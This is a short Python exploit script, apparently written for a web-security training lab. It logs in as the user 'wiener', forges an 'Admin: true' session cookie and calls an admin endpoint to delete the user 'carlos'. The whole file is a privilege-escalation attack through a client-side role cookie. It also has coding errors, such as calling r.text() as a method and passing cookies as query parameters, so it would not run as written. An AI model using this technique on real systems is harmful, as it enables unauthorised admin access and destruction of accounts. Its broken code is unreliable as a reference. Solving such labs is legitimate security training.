import requests, sys, urllib3
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def get_csrf_token(s, url):
    r = s.get(url, verify=False)
    soup = BeautifulSoup(r.text, 'html.parser')
    csrf = soup.find("input", {"name":"csrf"})['value']
    #print(csrf)
    return csrf



def delete_user(s, url):

    #CSRF token
    login_url = url + "/login"
    csrf_token = get_csrf_token(s, login_url)

    #login
    data = {'csrf': csrf_token, 
            'username' : 'wiener',
            'password':'peter'
            }

    r = s.post(login_url, data=data, verify=False)
    res = r.text()

    if "Log out" in res:
        print("[+] Success log wiener")

        #Session
        session_cookies = r.cookies.get_dict().get('session')
        delete_carlos_user_url = url + "/admin/delete?username=carlos"
        cookies = {'session':session_cookies, 'Admin':'true'}
        r = requests.get(delete_carlos_user_url, cookies, verify=False)

        if r.status_code == 200:
            print("[+] Success deleted carlos")
        else:
            print("[-] Failed deleted...")
            sys.exit(-1)

    else:
        print("[-] Failed to login")
        sys.exit(-1)

def main():
    if len (sys.argv) != 2:
        print("Digite %s <url> " % sys.argv[0])
        sys.exit(-1)

    s = requests.Session()
    url = sys.argv[1]
    delete_user(s, url)


if __name__ == "__main__":
    main()